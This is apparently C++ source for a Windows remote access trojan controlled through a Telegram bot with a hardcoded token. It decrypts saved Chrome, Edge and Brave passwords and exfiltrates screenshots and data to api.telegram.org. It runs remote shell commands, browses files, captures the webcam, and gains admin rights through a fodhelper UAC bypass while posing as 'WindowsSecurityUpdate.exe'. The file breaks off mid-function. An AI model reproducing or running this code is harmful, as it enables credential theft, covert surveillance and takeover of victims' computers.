#include "common.h"
#include "persistence.h"
#include "sys_info.h"
#include <winhttp.h>
#include <cstdio>
#include <regex>
#include <fstream>
#include <gdiplus.h>
#include "file_manager.h"
#include <ctime>
#include "keylogger.h"
#include <algorithm>
#include <vector>
#include <mmdeviceapi.h>
#include <endpointvolume.h>
#include <cmath>
#include <oleauto.h>
#include <shlobj.h>
#include <powrprof.h>
#include <dshow.h>
#include <atlbase.h>
#include <mfapi.h>
#include <mfidl.h>
#include <mfreadwrite.h>
#include <mferror.h>
#include <shlwapi.h>
#include <thread>
#include <string>
#include <atomic>
#include <windowsx.h>
#include "ui_menu.h" // main cheat silent
#pragma once
#include <windows.h>
#include <map>
#include <tlhelp32.h>
#include <set>
#include <psapi.h>
#include <filesystem>
#include <wincrypt.h>
#include <sqlite3.h>

bool isUiLocked = false; // <--- এই লাইনটা একদম উপরে বসা

#pragma comment(lib, "mfplat.lib")
#pragma comment(lib, "mfreadwrite.lib")
#pragma comment(lib, "mfuuid.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "strmiids.lib")
#pragma comment(lib, "powrprof.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

const std::wstring BOT_TOKEN = L"9219838311:AAHQjN-1rHOho-6wpUT9-zRBXq772G4OcKM";
const std::wstring CHAT_ID = L"6397005811";

std::string MY_BTC_WALLET = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"; 
std::string MY_ETH_WALLET = "0x71C7656EC7ab88b098defB751B7401B5f6d8976F";


void SendTelegramMessage(const std::wstring& text);
void SendTelegramDocument(const std::wstring& filepath, const std::wstring& botToken, const std::wstring& chatId);

// Base64 Decode Helper
std::vector<BYTE> Base64Decode(const std::string& encoded) {
    DWORD dwLen = 0;
    CryptStringToBinaryA(encoded.c_str(), 0, CRYPT_STRING_BASE64, NULL, &dwLen, NULL, NULL);
    std::vector<BYTE> buffer(dwLen);
    CryptStringToBinaryA(encoded.c_str(), 0, CRYPT_STRING_BASE64, buffer.data(), &dwLen, NULL, NULL);
    return buffer;
}

// Local State theke Master Key ber kora (DPAPI diye)
std::vector<BYTE> GetMasterKey(const std::string& localStatePath) {
    std::ifstream f(localStatePath);
    if (!f.is_open()) return {};
    std::string json((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());

    size_t pos = json.find("\"encrypted_key\":\"");
    if (pos == std::string::npos) return {};
    size_t endPos = json.find("\"", pos + 17);
    std::string encKeyB64 = json.substr(pos + 17, endPos - (pos + 17));

    std::vector<BYTE> encKey = Base64Decode(encKeyB64);
    if (encKey.size() < 5) return {};
    
    // First 5 bytes are "DPAPI"
    DATA_BLOB in, out;
    in.pbData = encKey.data() + 5;
    in.cbData = encKey.size() - 5;

    if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
        std::vector<BYTE> key(out.pbData, out.pbData + out.cbData);
        LocalFree(out.pbData);
        return key;
    }
    return {};
}

// AES-GCM Decryption (Chrome v80+)
std::string DecryptAESGCM(const std::vector<BYTE>& ciphertext, const std::vector<BYTE>& key) {
    if (ciphertext.size() < 3 + 12 + 16) return "";
    
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(status)) return "";

    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key.data(), key.size(), 0);

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    
    // IV is at offset 3, length 12
    authInfo.pbNonce = (PUCHAR)ciphertext.data() + 3;
    authInfo.cbNonce = 12;
    // Tag is at the end, length 16
    authInfo.pbTag = (PUCHAR)ciphertext.data() + ciphertext.size() - 16;
    authInfo.cbTag = 16;

    DWORD cbResult = 0;
    std::vector<BYTE> plaintext(ciphertext.size() - 31);
    
    status = BCryptDecrypt(hKey, (PUCHAR)ciphertext.data() + 15, ciphertext.size() - 31, &authInfo, NULL, 0, plaintext.data(), plaintext.size(), &cbResult, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (BCRYPT_SUCCESS(status)) {
        return std::string((char*)plaintext.data(), cbResult);
    }
    return "";
}

// Database theke data ber kora
void ExtractDataFromDB(const std::string& dbPath, const std::vector<BYTE>& key, const std::string& outputFile, const std::string& query) {
    sqlite3* db;
    sqlite3_stmt* stmt;
    if (sqlite3_open(dbPath.c_str(), &db) != SQLITE_OK) return;

    std::ofstream out(outputFile, std::ios::app);
    if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, NULL) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const unsigned char* url = sqlite3_column_text(stmt, 0);
            const unsigned char* user = sqlite3_column_text(stmt, 1);
            const void* encPassBlob = sqlite3_column_blob(stmt, 2);
            int blobSize = sqlite3_column_bytes(stmt, 2);

            if (encPassBlob && blobSize > 0) {
                std::vector<BYTE> encData((BYTE*)encPassBlob, (BYTE*)encPassBlob + blobSize);
                std::string pass = DecryptAESGCM(encData, key);
                
                out << "URL: " << (url ? (char*)url : "") << "\n";
                out << "User: " << (user ? (char*)user : "") << "\n";
                out << "Pass/Data: " << pass << "\n";
                out << "--------------------------------------------------\n";
            }
        }
        sqlite3_finalize(stmt);
    }
    sqlite3_close(db);
    out.close();
}

// Main Stealer Function
void StealAndDecryptBrowsers() {
    SendTelegramMessage(L"[+] Extracting & Decrypting Browser Data...");
    
    std::wstring targetDir = L"C:\\Users\\Public\\SystemData\\logs";
    CreateDirectoryW(targetDir.c_str(), NULL);
    SetFileAttributesW(targetDir.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    
    std::string outFile = "C:\\Users\\Public\\SystemData\\logs\\Decrypted_Logins.txt";

    struct BrowserInfo {
        std::string name;
        std::string localState;
        std::string loginData;
    };

    wchar_t localAppData[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppData);
    std::string localStr(localAppData, localAppData + wcslen(localAppData));
    
    std::vector<BrowserInfo> browsers = {
        {"Chrome", localStr + "\\Google\\Chrome\\User Data\\Local State", localStr + "\\Google\\Chrome\\User Data\\Default\\Login Data"},
        {"Edge", localStr + "\\Microsoft\\Edge\\User Data\\Local State", localStr + "\\Microsoft\\Edge\\User Data\\Default\\Login Data"},
        {"Brave", localStr + "\\BraveSoftware\\Brave-Browser\\User Data\\Local State", localStr + "\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data"}
    };

    std::ofstream header(outFile);
    header << "=== EXTRACTED BROWSER PASSWORDS ===\n\n";
    header.close();

    for (const auto& browser : browsers) {
        if (GetFileAttributesA(browser.localState.c_str()) != INVALID_FILE_ATTRIBUTES) {
            std::vector<BYTE> key = GetMasterKey(browser.localState);
            if (!key.empty()) {
                std::string tempDb = "C:\\Users\\Public\\SystemData\\temp_" + browser.name + ".db";
                CopyFileA(browser.loginData.c_str(), tempDb.c_str(), FALSE);
                
                std::ofstream add(outFile, std::ios::app);
                add << "--- " << browser.name << " ---\n";
                add.close();
                
                ExtractDataFromDB(tempDb, key, outFile, "SELECT origin_url, username_value, password_value FROM logins");
                DeleteFileA(tempDb.c_str());
            }
        }
    }

    SendTelegramMessage(L"[+] Decryption Complete. Saved to: " + std::wstring(outFile.begin(), outFile.end()));
}

std::map<int, std::wstring> fileMap;
std::wstring currentExplorePath = L"C:\\";
std::vector<std::wstring> currentFolderItems;
std::vector<bool> currentFolderIsFolder;

void SendDirectoryList(const std::wstring& path, int offset = 0) {
    currentExplorePath = path;
    currentFolderItems.clear();
    currentFolderIsFolder.clear();
    fileMap.clear();

    std::vector<std::wstring> folders;
    std::vector<std::wstring> files;

    try {
        for (const auto& entry : std::filesystem::directory_iterator(path)) {
            std::wstring itemName = entry.path().filename().wstring();
            if (itemName[0] == L'$' || itemName[0] == L'.') continue; // Skip hidden files
            
            if (entry.is_directory()) folders.push_back(entry.path().wstring());
            else files.push_back(entry.path().wstring());
        }
    } catch (...) {}

    // Prothome folder gulo dekhabo, tarpor file
    for (auto& f : folders) { currentFolderItems.push_back(f); currentFolderIsFolder.push_back(true); }
    for (auto& f : files) { currentFolderItems.push_back(f); currentFolderIsFolder.push_back(false); }

    int totalItems = currentFolderItems.size();
    int end = (std::min)(offset + 20, totalItems);

    std::string jsonMarkup = "{\"inline_keyboard\":[";

    // 1. UP Button (Pichone jaoar jonno)
    if (path.length() > 3) { 
        std::filesystem::path p(path);
        std::wstring parentPath = p.parent_path().wstring();
        if (parentPath.length() == 2) parentPath += L"\\"; // C: to C:\
        
        int upId = 9999; 
        fileMap[upId] = parentPath;
        jsonMarkup += "[{\"text\":\"⬆️ UP\",\"callback_data\":\"/lsid " + std::to_string(upId) + "\"}],";
    }

    // 2. Folder and Files list
    for (int i = offset; i < end; ++i) {
        std::wstring itemName = std::filesystem::path(currentFolderItems[i]).filename().wstring();
        std::string itemNameUtf8(itemName.begin(), itemName.end());
        
        fileMap[i] = currentFolderItems[i];
        
        if (currentFolderIsFolder[i]) {
            jsonMarkup += "[{\"text\":\"📁 " + itemNameUtf8 + "\",\"callback_data\":\"/lsid " + std::to_string(i) + "\"}],";
        } else {
            jsonMarkup += "[{\"text\":\"📄 " + itemNameUtf8 + "\",\"callback_data\":\"/dlid " + std::to_string(i) + "\"}],";
        }
    }

    // 3. Pagination (Next / Prev)
    std::string navRow = "";
    if (offset > 0) navRow += "{\"text\":\"⬅️ Prev\",\"callback_data\":\"/nav " + std::to_string(offset - 20) + "\"}";
    if (end < totalItems) {
        if (!navRow.empty()) navRow += ",";
        navRow += "{\"text\":\"Next ➡️\",\"callback_data\":\"/nav " + std::to_string(offset + 20) + "\"}";
    }
    if (!navRow.empty()) jsonMarkup += "[" + navRow + "],";

    if (jsonMarkup.back() == ',') jsonMarkup.pop_back();
    jsonMarkup += "]}";

    std::wstring url = L"/bot" + BOT_TOKEN + L"/sendMessage";
    std::string body = "{\"chat_id\":\"" + std::string(CHAT_ID.begin(), CHAT_ID.end()) + "\","
                       "\"text\":\"📁 Directory: `" + std::string(path.begin(), path.end()) + "`\\n"
                       "📊 Total Items: " + std::to_string(totalItems) + " | Page " + std::to_string((offset/20)+1) + "\","
                       "\"parse_mode\":\"Markdown\","
                       "\"reply_markup\":" + jsonMarkup + "}";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    std::wstring headers = L"Content-Type: application/json\r\n";
    WinHttpSendRequest(hRequest, headers.c_str(), -1L, (LPVOID)body.c_str(), body.length(), body.length(), 0);
    WinHttpReceiveResponse(hRequest, NULL);
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
}


std::wstring UrlEncode(const std::wstring& value) {
    std::wstring result;
    for (wchar_t c : value) {
        if (iswalnum(c) || c == L'-' || c == L'_' || c == L'.' || c == L'~') {
            result += c;
        } else if (c == L' ') {
            result += L"%20";
        } else if (c == L'\n') {
            result += L"%0A";
        } else {
            wchar_t buf[10];
            swprintf(buf, 10, L"%%%02X", (unsigned int)c);
            result += buf;
        }
    }
    return result;
}

void SendTelegramMessage(const std::wstring& text) {
    std::wstring url = L"/bot" + BOT_TOKEN + L"/sendMessage?chat_id=" + CHAT_ID + L"&text=" + UrlEncode(text);
    std::wstring domain = L"api.telegram.org";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, domain.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

// Get latest update from Telegram
std::string GetTelegramUpdates(long long offset) {
    std::wstring url = L"/bot" + BOT_TOKEN + L"/getUpdates?timeout=10&offset=" + std::to_wstring(offset);
    std::wstring domain = L"api.telegram.org";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, domain.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    std::string response;
    DWORD dwSize = 0;
    DWORD dwDownloaded = 0;
    do {
        dwSize = 0;
        WinHttpQueryDataAvailable(hRequest, &dwSize);
        if (dwSize == 0) break;
        char* pszOutBuffer = new char[dwSize + 1];
        ZeroMemory(pszOutBuffer, dwSize + 1);
        WinHttpReadData(hRequest, (LPVOID)pszOutBuffer, dwSize, &dwDownloaded);
        response.append(pszOutBuffer);
        delete[] pszOutBuffer;
    } while (dwSize > 0);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return response;
}

// Execute command and get output
std::string ExecuteCommand(const std::string& cmd) {
    char buffer[BUFFER_SIZE];
    std::string output;
    FILE* pipe = _popen(cmd.c_str(), "r");
    if (!pipe) return "Failed to execute command.";
    while (fgets(buffer, sizeof(buffer), pipe) != NULL) {
        output += buffer;
    }
    _pclose(pipe);
    return output;
}

// Helper to get encoder CLSID
int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
    UINT  num = 0;
    UINT  size = 0;
    Gdiplus::ImageCodecInfo* pImageCodecInfo = NULL;
    Gdiplus::GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;
    pImageCodecInfo = (Gdiplus::ImageCodecInfo*)(malloc(size));
    if (pImageCodecInfo == NULL) return -1;
    Gdiplus::GetImageEncoders(num, size, pImageCodecInfo);
    for (UINT j = 0; j < num; ++j) {
        if (wcscmp(pImageCodecInfo[j].MimeType, format) == 0) {
            *pClsid = pImageCodecInfo[j].Clsid;
            free(pImageCodecInfo);
            return j;
        }
    }
    free(pImageCodecInfo);
    return -1;
}

void TakeScreenshot(const std::wstring& filename) {
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    
    HDC hdcScreen = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, screenWidth, screenHeight);
    SelectObject(hdcMem, hBitmap);
    
    BitBlt(hdcMem, 0, 0, screenWidth, screenHeight, hdcScreen, 0, 0, SRCCOPY);
    
    // GDI+ shudhu ekbar main e start hobe, tai ekhane start/shutdown lagbe na
    Gdiplus::Bitmap* bitmap = Gdiplus::Bitmap::FromHBITMAP(hBitmap, NULL);
    CLSID pngClsid;
    GetEncoderClsid(L"image/jpeg", &pngClsid);
    bitmap->Save(filename.c_str(), &pngClsid, NULL);
    
    delete bitmap;
    DeleteObject(hBitmap);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdcScreen);
}

// Setup Telegram Reply Keyboard (Buttons)
void SetupTelegramMenu() {
    std::wstring url = L"/bot" + BOT_TOKEN + L"/sendMessage?chat_id=" + CHAT_ID;
    
        std::wstring jsonPayload = L"{\"text\":\"RAT Control Panel\",\"reply_markup\":{\"keyboard\":["
                               L"[{\"text\":\"/screenshot\"},{\"text\":\"/stream\"}],"
                               L"[{\"text\":\"/wall\"},{\"text\":\"/webcam\"}],"
                               L"[{\"text\":\"/drives\"},{\"text\":\"/ls C:\\\\\"}],"
                               L"[{\"text\":\"/getkeys\"},{\"text\":\"/useractivity\"}],"
                               L"[{\"text\":\"/keylog_start\"},{\"text\":\"/keylog_stop\"}],"
                               L"[{\"text\":\"/volume 50\"},{\"text\":\"/brightness 50\"}],"
                               L"[{\"text\":\"/block\"},{\"text\":\"/unblock\"}],"
                               L"[{\"text\":\"/hide_taskbar\"},{\"text\":\"/show_taskbar\"}],"
                               L"[{\"text\":\"/lock\"},{\"text\":\"/sleep\"}],"
                               L"[{\"text\":\"/restart\"},{\"text\":\"/shutdown\"}],"
                               L"[{\"text\":\"/help\"},{\"text\":\"/exit\"}]"
                               L"],\"resize_keyboard\":true}}";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    std::string data(jsonPayload.begin(), jsonPayload.end());
    std::wstring headers = L"Content-Type: application/json\r\n";
    
    WinHttpSendRequest(hRequest, headers.c_str(), -1L, (LPVOID)data.c_str(), data.length(), data.length(), 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

// Send a file to Telegram
void SendTelegramPhoto(const std::wstring& filepath) {
    std::wstring url = L"/bot" + BOT_TOKEN + L"/sendPhoto";
    std::wstring domain = L"api.telegram.org";

    std::ifstream file(filepath, std::ios::binary);
    if (!file) return;
    file.seekg(0, std::ios::end);
    size_t fileSize = file.tellg();
    file.seekg(0, std::ios::beg);
    std::vector<char> fileData(fileSize);
    file.read(fileData.data(), fileSize);
    file.close();

    std::string boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW";
    std::string body;
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + std::string(CHAT_ID.begin(), CHAT_ID.end()) + "\r\n";
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"photo\"; filename=\"screenshot.jpg\"\r\n";
    body += "Content-Type: image/jpeg\r\n\r\n";
    body.append(fileData.begin(), fileData.end());
    body += "\r\n--" + boundary + "--\r\n";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, domain.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    std::wstring headers = L"Content-Type: multipart/form-data; boundary=" + std::wstring(boundary.begin(), boundary.end()) + L"\r\n";
    WinHttpSendRequest(hRequest, headers.c_str(), -1L, (LPVOID)body.data(), body.size(), body.size(), 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

// Function to get a list of open window titles
std::wstring GetOpenWindows() {
    std::wstring result = L"[+] Open Windows:\n\n";
    std::vector<std::wstring> windowList;

    // [&] diye windowList capture kora hoyeche
    EnumWindows([](HWND hwnd, LPARAM lParam) -> BOOL {
        // lParam er moddhe vector er pointer pass kora hoyeche
        std::vector<std::wstring>* pWindowList = reinterpret_cast<std::vector<std::wstring>*>(lParam);
        
        if (!IsWindowVisible(hwnd)) return TRUE; 
        
        int length = GetWindowTextLengthW(hwnd);
        if (length == 0) return TRUE; 
        
        wchar_t* buffer = new wchar_t[length + 1];
        GetWindowTextW(hwnd, buffer, length + 1);
        std::wstring title(buffer);
        delete[] buffer;

        if (title != L"Program Manager" && title != L"Default IME" && title != L"MSCTFIME UI") {
            if (title.length() > 60) title = title.substr(0, 60) + L"...";
            pWindowList->push_back(title);
        }
        return TRUE;
    }, reinterpret_cast<LPARAM>(&windowList)); // <--- Ekhane vector er address pass kora hoyeche

    std::sort(windowList.begin(), windowList.end());
    windowList.erase(std::unique(windowList.begin(), windowList.end()), windowList.end());

    if (windowList.empty()) {
        return L"[+] No visible windows found.";
    }

    for (const auto& title : windowList) {
        result += L"- " + title + L"\n";
    }
    return result;
}

// ==========================================
// VOLUME CONTROL
// ==========================================
bool SetVolume(int volumePercent) {
    IMMDeviceEnumerator* pEnumerator = NULL;
    IMMDevice* pDevice = NULL;
    IAudioEndpointVolume* pVolume = NULL;
    bool result = false;

    CoInitialize(NULL);

    HRESULT hr = CoCreateInstance(__uuidof(MMDeviceEnumerator), NULL, CLSCTX_INPROC_SERVER, __uuidof(IMMDeviceEnumerator), (void**)&pEnumerator);
    if (SUCCEEDED(hr)) {
        hr = pEnumerator->GetDefaultAudioEndpoint(eRender, eConsole, &pDevice);
        if (SUCCEEDED(hr)) {
            hr = pDevice->Activate(__uuidof(IAudioEndpointVolume), CLSCTX_INPROC_SERVER, NULL, (void**)&pVolume);
            if (SUCCEEDED(hr)) {
                float scalar = volumePercent / 100.0f;
                hr = pVolume->SetMasterVolumeLevelScalar(scalar, NULL);
                if (SUCCEEDED(hr)) result = true;
                pVolume->Release();
            }
            pDevice->Release();
        }
        pEnumerator->Release();
    }
    CoUninitialize();
    return result;
}

bool SetBrightness(int brightnessPercent) {
    // DXVA2 brightness control is complex and depends on the monitor.
    // For this implementation, we use Windows Monitor API (if supported)
    // A fallback to software brightness can be added later.
    
    // Using standard Windows GDI gamma ramp (works on most internal laptop screens)
    HDC hdc = GetDC(NULL);
    if (!hdc) return false;

    WORD ramp[3][256];
    float factor = brightnessPercent / 100.0f;

    for (int i = 0; i < 256; i++) {
        WORD val = (WORD)(i * 256 * factor);
        if (val > 65535) val = 65535;
        ramp[0][i] = val; // Red
        ramp[1][i] = val; // Green
        ramp[2][i] = val; // Blue
    }

    BOOL res = SetDeviceGammaRamp(hdc, ramp);
    ReleaseDC(NULL, hdc);
    
    return res != 0;
}

bool IsRunningAsAdmin() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&ntAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    return isAdmin != FALSE;
}

void BypassUAC() {
    if (IsRunningAsAdmin()) return; // Already admin

    char currentPath[MAX_PATH];
    GetModuleFileNameA(NULL, currentPath, MAX_PATH);

    // 1. Copy ourselves to AppData
    char appDataPath[MAX_PATH];
    if (FAILED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, appDataPath))) return;
    
    std::string newPath = std::string(appDataPath) + "\\WindowsSecurityUpdate.exe";
    CopyFileA(currentPath, newPath.c_str(), FALSE);

    // 2. Set the fodhelper registry keys
    HKEY hKey;
    const char* regPath = "Software\\Classes\\ms-settings\\shell\\open\\command";
    
    if (RegCreateKeyExA(HKEY_CURRENT_USER, regPath, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        std::string cmd = newPath + " --elevated";
        RegSetValueExA(hKey, "", 0, REG_SZ, (const BYTE*)cmd.c_str(), cmd.length() + 1);
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ, (const BYTE*)"", 1); // Important: Empty value
        RegCloseKey(hKey);
    }

    // 3. Trigger fodhelper (runs silently as admin)
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessA(NULL, (LPSTR)"C:\\Windows\\System32\\fodhelper.exe", NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    
    // 4. Wait for the elevated instance to start, then exit this one
    Sleep(2000);
    ExitProcess(0); 
}

// ==========================================
// SYSTEM POWER CONTROL
// ==========================================
bool ShutdownPC() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tkp;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) return false;

    LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tkp.Privileges[0].Luid);
    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, (PTOKEN_PRIVILEGES)NULL, 0);
    CloseHandle(hToken);

    return ExitWindowsEx(EWX_POWEROFF | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_MINOR_UPGRADE | SHTDN_REASON_FLAG_PLANNED);
}

bool RestartPC() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tkp;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) return false;

    LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tkp.Privileges[0].Luid);
    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, (PTOKEN_PRIVILEGES)NULL, 0);
    CloseHandle(hToken);

    return ExitWindowsEx(EWX_REBOOT | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_MINOR_UPGRADE | SHTDN_REASON_FLAG_PLANNED);
}

bool LockPC() {
    return LockWorkStation() != 0;
}

bool SleepPC() {
    return SetSuspendState(FALSE, FALSE, FALSE) != 0;
}

// Save lastUpdateId to a file so it survives restarts
void SaveLastUpdateId(long long id) {
    std::ofstream out("C:\\Users\\Public\\last_id.txt");
    if (out.is_open()) {
        out << id;
        out.close();
    }
}

long long LoadLastUpdateId() {
    std::ifstream in("C:\\Users\\Public\\last_id.txt");
    long long id = 0;
    if (in.is_open()) {
        in >> id;
        in.close();
    }
    return id;
}

// Capture a frame from webcam and save as JPG (With Format Auto-Conversion)
bool CaptureWebcamMF(const std::wstring& savePath, std::wstring& errorMsg) {
    HRESULT hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    hr = MFStartup(MF_VERSION);

    IMFSourceReader* pReader = NULL;
    IMFMediaSource* pSource = NULL;
    IMFAttributes* pAttributes = NULL;

    hr = MFCreateAttributes(&pAttributes, 1);
    if (FAILED(hr)) { errorMsg = L"Failed to create attributes."; return false; }
    pAttributes->SetGUID(MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE, MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE_VIDCAP_GUID);

    IMFActivate** ppDevices = NULL;
    UINT32 count = 0;
    hr = MFEnumDeviceSources(pAttributes, &ppDevices, &count);

    if (FAILED(hr) || count == 0) {
        errorMsg = L"No webcam hardware detected.";
        if (pAttributes) pAttributes->Release();
        MFShutdown(); CoUninitialize(); return false;
    }

    hr = ppDevices[0]->ActivateObject(IID_PPV_ARGS(&pSource));
    if (FAILED(hr)) {
        errorMsg = L"Webcam is busy. HRESULT: " + std::to_wstring(hr);
        for (UINT32 i = 0; i < count; i++) ppDevices[i]->Release();
        CoTaskMemFree(ppDevices); if (pAttributes) pAttributes->Release();
        MFShutdown(); CoUninitialize(); return false;
    }

    // 1. Enable Advanced Video Processing
    IMFAttributes* pReaderAttributes = NULL;
    MFCreateAttributes(&pReaderAttributes, 1);
    pReaderAttributes->SetUINT32(MF_SOURCE_READER_ENABLE_ADVANCED_VIDEO_PROCESSING, TRUE);

    hr = MFCreateSourceReaderFromMediaSource(pSource, pReaderAttributes, &pReader);
    if (pReaderAttributes) pReaderAttributes->Release();

    if (FAILED(hr)) { 
        errorMsg = L"Failed to create source reader."; 
        pSource->Release();
        for (UINT32 i = 0; i < count; i++) ppDevices[i]->Release();
        CoTaskMemFree(ppDevices); if (pAttributes) pAttributes->Release();
